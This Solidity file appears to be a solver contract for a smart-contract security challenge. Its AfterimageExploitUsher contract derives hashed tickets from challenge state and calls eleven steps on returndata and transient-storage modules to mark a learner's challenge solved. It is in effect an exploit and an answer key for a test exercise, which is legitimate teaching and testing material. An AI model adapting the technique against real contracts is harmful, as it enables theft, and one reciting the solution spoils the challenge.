// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IChallengeLike {
    function register() external;
    function solve() external returns (address learner, bool solved, bytes32 hash);
    function isSolved() external view returns (bool);
    function returndataByLearner(address learner) external view returns (address);
    function transientByLearner(address learner) external view returns (address);
}

interface IAfterimageReturndataLike {
    function seed() external view returns (bytes32);
    function oversizeWords() external view returns (uint256);
    function oversizeProbeCount() external view returns (uint256);
    function boundedCaptureCount() external view returns (uint256);
    function expectedReturndataSize() external view returns (uint256);
    function cap() external view returns (uint256);
    function wakeFingerprint() external view returns (bytes32);
    function observedOversizeFingerprint() external view returns (bytes32);
    function veilGlyph() external view returns (bytes32);
    function surveyCommit() external view returns (bytes32);
    function spoolGlyph() external view returns (bytes32);
    function stagedCaptureWords() external view returns (uint256);
    function stagedCopyHash() external view returns (bytes32);
    function stagedCopySize() external view returns (uint256);
    function lacquerMark() external view returns (bytes32);

    function liftVeil(bytes32 memo, bytes32 ticket) external;
    function tasteWake(uint256 words, bytes32 receipt) external;
    function windSpool(uint256 words, bytes32 memo, bytes32 ticket) external;
    function sipSpool(bytes32 receipt) external returns (bytes memory out);
    function lacquerSpool(bytes32 receipt) external;
}

interface IAfterimageTransientLike {
    function seed() external view returns (bytes32);
    function nonce() external view returns (uint256);
    function successMask() external view returns (uint8);
    function ribbonKnot() external view returns (bytes32);
    function ribbonRoute() external view returns (bytes32);
    function lanternMark() external view returns (bytes32);

    function tieRibbon(bytes32 binder, bytes32 ticket) external;
    function pressGlass(bytes32 receipt) external;
    function echoGlass(bytes32 memo, bytes32 ticket) external;
    function pinLantern(bytes32 memo, bytes32 ticket) external;
    function snuffLantern(bytes32 receipt) external;
    function nameNight(bytes32 receipt) external;
}

contract AfterimageExploitUsher {
    function execute(address challengeAddr, address learner) external {
        IChallengeLike challenge = IChallengeLike(challengeAddr);
        address wakeAddr = challenge.returndataByLearner(learner);
        address shadeAddr = challenge.transientByLearner(learner);
        require(wakeAddr != address(0) && shadeAddr != address(0), "modules not initialized");

        IAfterimageReturndataLike wake = IAfterimageReturndataLike(wakeAddr);
        IAfterimageTransientLike shade = IAfterimageTransientLike(shadeAddr);

        bytes32 seed = wake.seed();
        require(seed != bytes32(0) && seed == shade.seed(), "seed mismatch");

        address usher = address(this);
        bytes32 transientRoute = keccak256(abi.encodePacked(seed, learner, usher, "TRANSIENT_ROUTE"));
        bytes32 wakeRoute = keccak256(abi.encodePacked(seed, learner, usher, "AFTER_ROUTE"));

        // 1) tieRibbon
        bytes32 binder = keccak256(abi.encodePacked(transientRoute, seed, usher, "TRANSIENT_BIND"));
        bytes32 tieTicket = keccak256(
            abi.encodePacked(seed, learner, usher, transientRoute, binder, shade.nonce() + 1, "TRANSIENT_BIND")
        );
        shade.tieRibbon(binder, tieTicket);

        // 2) liftVeil
        bytes32 liftMemo = keccak256(abi.encodePacked(wakeRoute, seed, usher, "AFTER_SURVEY_OPEN"));
        bytes32 liftTicket = keccak256(
            abi.encodePacked(seed, learner, usher, wakeRoute, liftMemo, wake.oversizeProbeCount() + 1, "AFTER_SURVEY_OPEN")
        );
        wake.liftVeil(liftMemo, liftTicket);

        // 3) tasteWake
        uint256 oversizeWords = wake.oversizeWords();
        bytes32 wakeReceipt = keccak256(abi.encodePacked(wake.veilGlyph(), oversizeWords, usher, wakeAddr, "AFTER_OVERSIZE"));
        wake.tasteWake(oversizeWords, wakeReceipt);

        // 4) pressGlass
        bytes32 pressReceipt = keccak256(abi.encodePacked(shade.ribbonKnot(), wake.veilGlyph(), usher, shadeAddr, "HOLD_DRAFT"));
        shade.pressGlass(pressReceipt);

        // 5) echoGlass
        bytes32 echoMemo =
            keccak256(abi.encodePacked(shade.ribbonKnot(), wake.surveyCommit(), shade.successMask(), "ROLLBACK_PROOF"));
        bytes32 echoTicket = keccak256(
            abi.encodePacked(
                seed,
                learner,
                usher,
                transientRoute,
                echoMemo,
                shade.ribbonKnot(),
                shade.successMask(),
                shade.nonce() + 1,
                "ROLLBACK_PROOF"
            )
        );
        shade.echoGlass(echoMemo, echoTicket);

        // 6) pinLantern
        bytes32 pinMemo =
            keccak256(abi.encodePacked(shade.ribbonKnot(), wake.wakeFingerprint(), shade.successMask(), "ARM_CLEANUP"));
        bytes32 pinTicket = keccak256(
            abi.encodePacked(
                seed,
                learner,
                usher,
                transientRoute,
                pinMemo,
                shade.ribbonKnot(),
                shade.successMask(),
                shade.nonce() + 1,
                "ARM_CLEANUP"
            )
        );
        shade.pinLantern(pinMemo, pinTicket);

        // 7) windSpool
        uint256 captureWords = _captureWordsFromSize(wake.expectedReturndataSize());
        bytes32 windMemo = keccak256(
            abi.encodePacked(
                wake.surveyCommit(),
                wake.observedOversizeFingerprint(),
                shade.ribbonKnot(),
                wake.cap(),
                captureWords,
                "AFTER_ARM"
            )
        );
        bytes32 windTicket = keccak256(
            abi.encodePacked(
                seed,
                learner,
                usher,
                wake.surveyCommit(),
                captureWords,
                windMemo,
                shade.successMask(),
                wake.boundedCaptureCount() + 1,
                "AFTER_ARM"
            )
        );
        wake.windSpool(captureWords, windMemo, windTicket);

        // 8) sipSpool
        bytes32 sipReceipt =
            keccak256(abi.encodePacked(wake.spoolGlyph(), wake.stagedCaptureWords(), usher, wakeAddr, "AFTER_EXEC"));
        wake.sipSpool(sipReceipt);

        // 9) lacquerSpool
        bytes32 lacquerReceipt = keccak256(
            abi.encodePacked(
                wake.spoolGlyph(),
                wake.stagedCopyHash(),
                wake.stagedCopySize(),
                shade.lanternMark(),
                usher,
                wakeAddr,
                "AFTER_SEAL"
            )
        );
        wake.lacquerSpool(lacquerReceipt);

        // 10) snuffLantern
        bytes32 snuffReceipt = keccak256(
            abi.encodePacked(shade.ribbonKnot(), wake.spoolGlyph(), shade.successMask(), usher, shadeAddr, "EXECUTE_CLEANUP")
        );
        shade.snuffLantern(snuffReceipt);

        // 11) nameNight
        bytes32 nightReceipt = keccak256(
            abi.encodePacked(shade.ribbonKnot(), wake.lacquerMark(), shade.ribbonRoute(), shade.nonce() + 1, "SEAL_LIFECYCLE")
        );
        shade.nameNight(nightReceipt);
    }

    function _captureWordsFromSize(uint256 expectedReturndataSize) internal pure returns (uint256) {
        require(expectedReturndataSize >= 64, "returndata too short");
        uint256 payload = expectedReturndataSize - 64;
        require(payload % 32 == 0, "unaligned payload");
        return payload / 32;
    }
}
